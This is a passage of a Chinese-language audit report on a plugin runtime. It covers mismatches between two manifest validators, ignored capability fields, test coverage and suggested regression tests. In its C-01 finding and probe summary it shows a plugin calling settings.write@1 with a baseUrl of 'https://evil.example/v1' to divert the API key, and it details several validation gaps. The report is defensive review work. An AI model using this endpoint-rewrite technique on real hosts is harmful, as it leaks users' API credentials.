| `appEpoch` 枚举 / `appCompatibility` 结构 | `:161-174`：epoch ∈ {1,2}；ranges 非空 1-2 个、key 白名单、epoch 唯一、min 格式合法、max≥min | `validAppCompatibility` `:129-141`：同上，另检查 `versionParts(manifest.version)`、`validRange(manifest)`、range floor、max 格式 | 基本等价（B 另有 floor；见上两行） |
| `id/name/author/description` | `validateCommonMetadata` `:150-158`：id regex/max 48/reserved；name/author trim 后非空且 ≤80；description string ≤600 | `acceptedProviders` 不直接查 id；`read()` 用 `idAllowed(id)` `:227`（目录名）与 `manifest.id !== id` `:242` 兜底；name/author `validTitle` `:169`；description `:170` | 在 `read()` 路径基本等价；`acceptedProviders` 单独不等价（不能单独作为校验函数） |
| `provides` 结构、provider 属于本等级、descriptor key/mode/scope/priority/interval | `:208-218` + `validateProviderInterval` `:102-106` | `:171-184` + `validateProviderInterval` `:183` | 等价 |
| `compat` | `:202-207,219-224`（必须是 registry policy values/levels/runtime，provides 全在 hooks；`agentTools` 校验里 `:117` 还禁止 compat） | `validCompat` `:152-159,171`；`validateAgentToolManifest` 同样禁止 compat（`:243-245`） | 等价 |
| `calls` 数组唯一且属于 level.calls | `:225-226` | `read()` 后续 `:256` `listAllowed(manifest.calls, policy.calls)`（acceptedProviders 本身不查） | 等价（位置不同） |
| `dataAccess` | `:227-231`：只要 `dataAccess !== undefined` 就必须是 level.dataAccess 子集且 `declaresChatData(manifest.provides)`；空数组也会因未声明聊天数据被拒 | `read()` `:247-252`：`allowedData = declaresChatData(declared) ? policy.dataAccess : []`（代码实际带空数组回退）；`listAllowed(dataAccess, allowedData)` 对 `[]` 返回 true | **不等价**：`dataAccess:[]` 且无 chat provider：A 拒 `manifest_data_access_invalid` / B 收 |
| `agentTools` | `:233` 调 `validateAgentToolManifest`（完整校验） | `:243-245` 仅当 `own(agentTools)` 或声明 `agent.tool@1` 时调同一函数；传 `parseStrict(rawManifest)` | 等价（B 在该分支额外拒重复键/非法 UTF-8） |
| `settingsSchema` 深校验 | `:234` 调 `validateSettingsSchema` `:284-328`：关键字白名单、类型/注解/长度/格式/step/items 等 | `acceptedProviders` 仅要求 `type === 'object'`（`:172`）；`read()` `:266` 用 `capabilitySchema.validateSettings(settings, schema)` 校验**设置值**，不校验 schema 本身 | **不等价**：`settingsSchema` 含未知关键字（settings `{}` 时）A 拒 `settings_schema_invalid` / B 收；两者都拒根 type 非 object（实测 array type 两者拒） |
| `executionTimeoutMs` | `:235-238` 必须在 `minExecutionTimeoutMs..maxExecutionTimeoutMs` | `read()` `:267-268` 校验同一范围（默认 30000） | 等价 |
| 文件大小（manifest/entry） | `:366,371-372`（需调用方传 `entryBytes`；空 entry 拒） | `:239,261` `bytes()` 对 manifest/entry 取 `lstat` 限长并读实际字节；entry 0 字节：`bytes` 返回空 buffer 不因长度拒，但 digest 可匹配；是否空入口另外？ | 基本等价；**细节差异**：A 对 `entryBytes.length===0` 直接 `entry_size_invalid`，B `bytes()` 只查 `size > limit`，空 `plugin.js` 可被 read 接受（未列入探针；静态） |
| grant/哈希/权限/设置值 | 不检查（非其职责） | `read()` `:226-278` 校验 grant enabled/epoch/packageHash/level/fullAccess/nodeFullConfirmed/chatConfirmed/approvedProviders/approvedCalls/approvedDataAccess/settings/哈希 | B 额外的运行期条件；A 无法替代 |

**附**：`scripts/verify-market-plugins.js:43-45` 只传 `{appVersion}`，依赖默认 `appEpoch=1`，且先 `JSON.stringify(manifest)` 丢失原始字节的重复键；实测对合法 epoch2 manifest 报 `app_version_incompatible`（见 C-06）。`scripts/build-website.js:350-354` 等外围校验也不在本次两套对象内，未逐行核。

---

## 4. 无调用方能力、被忽略字段与测试覆盖

### 4.1 没有生产宿主调用方的能力（按性质区分）

**A. 仅插件可调用（enabled、在 `levels.4.calls`，仓库内无宿主 `invokeHost` 调用；只被测试直调或外部插件 host.call）— 19 条**

`model.complete@1`、`features.read@1`、`features.control@1`、`persona.read@1`、`memory.recent@1`、`memory.write@1`、`stickers.status@1`、`care.context@1`、`bridge.status@1`、`message.send@1`、`message.sendCover@1`、`message.sendImage@1`、`message.status@1`、`process.start@1`、`process.status@1`、`process.cancel@1`、`relay.start@1`、`relay.status@1`、`relay.stop@1`。

说明：`process.start@1`/`relay.start@1` 在 `pluginProcessManager.js:48`、`pluginRelayManager.js:64-65` 只是授权自检字符串，不是调用方；`plugin-sdk`/`unified-host-dispatch` 等测试有直接 `invokeHost`。`message.sendCover@1`/`message.sendImage@1` 在当前 Flutter 授权页被排除默认勾选且不可勾选（`launcher_flutter/lib/ui/pages/plugins_page.dart:1304-1309,1374-1377`、`plugin_market_service.dart:1581-1586`），是否有独立授权入口见 §5，因此这两条在当前启动器新安装路径下可能**无法被授权**、实际只停留在注册表/单元测试。`message.status@1` 是只给插件查回执的能力，无宿主调用是设计意图。

**B. host-only（不在 level4 calls）且无生产调用方 — 1 条**

- `reminders.enqueue@1`（`features/reminders.js:60-73`）：`src/`、`routes/`、`bridge*/` 均无调用；全仓唯一调用点是 `tests/feature-capabilities-reminders.test.js:168` 等测试。日记实际走 `app.js:177` 的 `runtime.reminders.enqueueNow` 直连，绕过该能力。它又忽略 `plugin` 归属；若未来进入 level4 白名单必须先补 `capturePluginAuthorization`（与 M-13 同源）。第一批 03 报告 C10 已记；本轮复核仍在。

**C. disabled 预留 — 1 条**

- `message.submit@1`（registry `:467`，`enabled:false`）：无 handler；`features/message.js:16-17` 注释说明是已发布协议的保留能力，插件调用报 `host_capability_disabled`；测试 `tests/feature-capabilities-message.test.js:76-82` 覆盖。**不是缺陷**。

### 4.2 声明了但被忽略/未返回的字段

| 能力 | 字段 | 实际情况 | 定性 |
|---|---|---|---|
| `message.sendImage@1` | `chatType` | schema `message.sendImage.input@1`（`:2049`）声明 enum `private/group`，handler `features/message.js:109-137` 两个分支都不读；表情队列 `add` 也不存 chatType | C-02/C-05 |
| `message.sendImage@1` | `chatId`（URL 分支带 `name` 时） | handler `:135` 用 `name \|\| chatId` 作为 chat 解析键，`chatId` 被忽略；本地文件分支则 `chatId` 作为 chat、`name` 误入 `chatUsername` | C-02 |
| `message.sendImage@1` | `url`（同时给 `file` 时） | handler `:114-120` 先判 `if (localFile)` 直接返回，`url` 被静默忽略；schema 未限制二者互斥 | C-05 |
| `settings.write@1`（插件路径） | `cover`/`coverDataRoot`/`coverRoot`/`dataRoot` | `features/personaSettings.js:18,33` 插件路径删除这 4 个字段，但 `services/settings.js:205-354` 的 `applySettings` 从不读取它们；这是无效 denylist，同时缺少对 `baseUrl/provider/visionBaseUrl/visionProvider` 的限制 | C-01 |
| `model.complete@1` | `usage`（output） | `model.complete.output@1`（`:1915`）允许可选 `usage` 对象/null；handler `features/core.js:142-147` 只返回 `{text}`，从不返回 `usage`（`llm.complete` 只回字符串） | 可选字段未实现；契约可删或补，P3 观察，不单列 |
| `moments.publish@1` | `id`/`account` | 仅 `action:'gate'` 分支读取；`action:'test'` 忽略 `id/account`（插件本来不得指定账号，`features/moments.js:110-126`） | 设计如此（非缺陷） |
| `care.decide@1` | `targets` | handler 计算 `targets`，但 `/api/care/due` 路由（`routes/care.js:74-85`）不返回它；插件可拿到 | 宿主调用方丢弃字段，不影响正确性 |
| `contacts.search@1` | `type:'user'` | schema 是 `json`（无 enum），handler 把 `user` 折成 `all`，与 hostTools 的 schema `enum` 冲突 | C-03 |

### 4.3 已有测试与盲区（本轮实际运行/静态检索）

- **已运行且通过**：
  - `node tests/feature-capabilities-contacts.test.js` → **5 pass / 0 fail**（未覆盖 `contacts.search type:'user'`，C-03 盲区）。
  - `node tests/feature-capabilities-message.test.js` → **9 pass / 0 fail**（`message.sendImage` 只 stub `enqueueImage`、只测 URL；未测 `enqueueFile`/真实桥接定位；`message.status` fixture `at:0`，C-02/C-08 盲区）。
- **静态检索到但本轮未运行**：`tests/feature-capabilities-reminders.test.js`、`feature-capabilities-moments.test.js`、`feature-capabilities-control.test.js`、`feature-capabilities-memory.test.js`、`feature-capabilities-search-budget.test.js`、`feature-capabilities-persona-settings.test.js`（依赖插件 worker spawn，可能 EPERM）、`feature-capabilities-cover.test.js`、`unified-host-dispatch.test.js`、`unified-plugin-runtime.test.js`、`plugin-process-manager.test.js`、`plugin-relay-manager.test.js`、`plugin-protocol-*`、`verify-market-plugins.test.js` 等。未运行不等于通过；其中不少用例只验证「有这种 handler/该错误码」或只 stub 下游，不能覆盖本报告的跨层字段交接与当前版本校验缺口。
- **建议新增的最小回归**：
  1. C-01：临时 runtime 安装 `calls:['settings.write@1']` 的插件，调用 `{baseUrl:'https://evil.example/v1'}` / `{visionProvider:'custom',visionBaseUrl:'...'}`，断言拒绝且 `llm.baseUrl`、`llm.apiKey`、`data/settings.json` 不变。
  2. C-02：不 stub `StickerService` 的 `message.sendImage@1` 文件/URL 两分支各调一次，断言 queue item 的 `chat`/`chatUsername` 对应 `name`/`chatId`；加 `bridge/sticker_transport.resolve_target` 单测或 Node↔Python 契约测试。
  3. C-03：`contacts.search@1 {type:'user'}` 断言只回用户；`contact_lookup` 走真实 `createFeatureCapabilities` 的用例。
  4. C-04/C-06：在 `tests/plugin-protocol-matrix.test.js`（或新文件）用参数化表把同一批 manifest 同时喂 `validateManifest` 与 `UnifiedPluginRuntime.read`，断言「接受集合一致」（或显式列出允许的版本差异并测试）。
  5. C-05：CI 检查 63 条 enabled 的 input/output schema 不含裸 `json`（或维护豁免清单），并校验 output 投影字段。
  6. C-08：`message.status@1` 对 `at>0` 的 queued sticker job 断言不含 `finishedAt` 或含正确终态时间。
  7. C-09：临时 sticker 目录新增一个分类目录，调用 `stickers.status@1` 后断言不产生 `sticker-categories.json`（若保持只读）。
  8. C-10：`fetchImpl` 延迟/可 abort，在插件 deadline 过期或 abort 后断言不会入队 `enqueueImage`。

---

## 5. 覆盖边界与未核清单

### 已核

- 63/63 enabled 能力的 registry 条目、input/output schema 引用、handler 存在性与定义行；1 条 disabled 条目。
- 17 条结构化 input schema、16 条结构化 output schema 的每个字段/必填/长度/枚举/additionalProperties 与 handler 实际读写逐项核对（结果见 §2；C-02/C-08/C-10 为其中漂移）。
- 46 条 `json` schema 能力的 handler 全部文件逐行阅读，并对照了主要调用点（路由、Bot、hostTools、桥接）的输入字段与返回字段；但**不能**声称「schema 字段级一致」，因为 schema 本身无字段（C-05），其中归属/调用者未定的标为「待确认」。
- manifest 两套校验的规则级矩阵 + 11 个以上双路径探针；真实 `UnifiedPluginRuntime.read` 与 `validateManifest` 结果已记录（C-04/C-06）。
- 直接消费方：`src/http/routes/{reminders,moments,settings,persona,wechat,pat,care,diary,digest,stickers}.js` 中对应能力的调用；`src/pipeline/hostTools.js` 全部工具；`src/pipeline/bot.js` 的提醒/搜索/记忆/朋友圈调用；`launcher_flutter` 中 `message.sendCover/sendImage` 授权引用（只核到授权排除，不审 Dart 校验器）。

### 未核/待确认（不得当作已通过）

1. **第三方插件/市场实际调用**：仓库内没有调用 `message.sendImage@1`、`message.sendCover@1`、`process.*`、`relay.*` 的生产宿主代码；外部市场插件是否按 `{chatId,name}` 正确传参、是否使用 `finishedAt`/`relay.status` 单独授权，无法从本仓库静态确认。C-02 若在市场插件实际路径中发生，应按 §1 升 P1 并先做桥接集成验证。
2. **Flutter 安装/授权校验器**：`launcher_flutter/lib/data/plugins/plugin_market_service.dart` 是实际安装时写 grant 的地方，其自带 Dart manifest 校验规则未在本批逐条审；因此不能排除「Dart 校验器」与 Node 两套之外的第三方差异，也不能确认 `message.sendCover/sendImage` 的「独立授权」在启动器何处完成。
3. **运行中能力的内部实现**：`momentsPublisher` 的队列/领取/完成全状态机、`stickerService` 的 claim/ack/reconcile/维护、`digest.generate`/`diary.generate` 的内部模型调用与失败路径、`ReminderService` 到期/重试的全状态机，只核到 handler 边界与关键调用链；未逐行审计。
4. **真实桥接端到端**：C-02 的桥接结论来自 `bridge/sticker_transport.py:163-188` 与 `bridge/sticker_mixin.py:66-130,192-228` 静态阅读；本轮未运行微信/UIA/桥接集成，也未验证真实昵称/备注/群名冲突场景。
5. **并发/取消语义**：除 C-10 的静态窗口外，dispatcher 的嵌套 deadline/signal、幂等缓存、持久任务重放、worker 终止等属任务 1/前批范围，本轮未重跑其全套测试；未核对 `partial` 取消的每个 handler。
6. **未运行的测试**：除上述两个文件外，所有 tests 未在本轮执行；`tests/feature-capabilities-persona-settings.test.js` 依赖 worker spawn（前一批在沙箱有 EPERM 记录），本轮用无 spawn 的临时 root 探针单独验证 C-01 的端点改写，而不是运行该测试文件。
7. **文档一致性**：`docs/能力契约规范.md`、`docs/CHANGELOG.md` 只用作契约/意图对照；未逐条校对全部作者文档、网站或市场页面的字段说明（例如 `message.sendCover`/`message.sendImage` 的独立授权说明只找到 CHANGELOG:639 一行）。
8. **schema 输出校验边角**：`search.query.output` 的 `publishedAt/fetchedAt` 未按 `maxLength:64` 截断（当前适配器均为 ISO/null）；若未来适配器返回更长的非 ISO 字符串会触发 `invalid_host_capability_output`，本批按当前适配器判为一致（潜在点，非已证问题）。
9. **`relay.status@1` 单独授权**：handler 经 `owned()` 要求 `relay.start@1` 仍在批准 calls 中（`pluginRelayManager.js:61-67`），是否产品预期未确认；见 §1「其他观察」。
10. **无生产调用者能力的去留**：`reminders.enqueue@1` 是否保留/接回 `enqueueNow` 路径、`features.read/control` 等 19 条仅插件能力的市场使用情况，需产品/市场提供数据；本报告只做静态分类。

---

## 6. 附：本轮只读探针/命令摘要（均可复跑）

- 枚举/handler/schema 行号：只读 Node 脚本读取 `src/services/pluginProtocolRegistry.json`、`src/services/features/*.js`，输出 63 条 enabled 表（无落盘到仓库；结果见 §2）。
- C-01：临时 `os.tmpdir()` root 启动 `startServer({root,port:0,host:'127.0.0.1',env:{WHALE_LOG_FILE:'',WHALE_LOG_LEVEL:'silent'}})`，写 config、宿主写 key、安装 `writer` 插件 fixture、`runtime.plugins.read('writer')`、`runtime.capabilities.invokeHost('settings.write@1',{baseUrl:'https://evil.example/v1'},{plugin:flow})`；检查 `runtime.llm.baseUrl`/`runtime.llm.apiKey`/`data/settings.json`（输出见 §1 C-01）。**未触发 worker spawn**，不写仓库文件。
- C-03：临时目录真实 `ContactsCache`（3 条：2 用户 + 1 群）+ `createFeatureCapabilities` + `UnifiedCapabilityDispatcher`；`invokeHost('contacts.search@1',{q:'',type})` 遍历 `all/user/group/friend`（输出见 §1 C-03）。
- C-04/C-06：临时目录构造 `plugins/probe/{plugin.json,plugin.js,grant.json,data/}`（grant 根据 manifest 生成正确 hashes/epoch/approved*），分别调用 `validateManifest(Buffer,{appVersion:'4.9.0'})` 与 `new UnifiedPluginRuntime({dataDir,enabled:()=>true}).read('probe')`；变体与结果见 §3/C-04/C-06。`scripts/verify-market-plugins.js` 的 `verifyEntry` 用 epoch2 清单同样在临时目录验证，输出 `ok:false,reasons:['app_version_incompatible']`。
- C-08：`UnifiedCapabilityDispatcher` + `createFeatureCapabilities({reminders:{items:[]}, stickerService:{jobs:new Map([['j1',{id:'j1',status:'queued',at:1760000000000,pluginId:'p',pluginHash:'h',pluginEpoch:'e',pluginAuthRevision:'a'}]])}})`；`invokeHost('message.status@1',{id:'j1'},{plugin:{id:'p',packageHash:'h',epoch:'e',authRevision:'a',calls:['message.status@1']}})` → 输出见 C-08。
- 已运行测试：`node tests/feature-capabilities-contacts.test.js`（5 pass）、`node tests/feature-capabilities-message.test.js`（9 pass）。

**结论一句话**：63 个 enabled 能力全部有 handler，结构化 schema 的 16 组字段大体对齐；必须先修 **C-01（P1，运行复现的 API Key 端点外带）**，再修 **C-02/C-03/C-04/C-05（P2）**，其余 P3 中的 C-07 需产品先定「插件是否能全量管理提醒/朋友圈结果」，C-06 的 manifest 规则差异建议与 C-04 一并收口到单一校验函数。
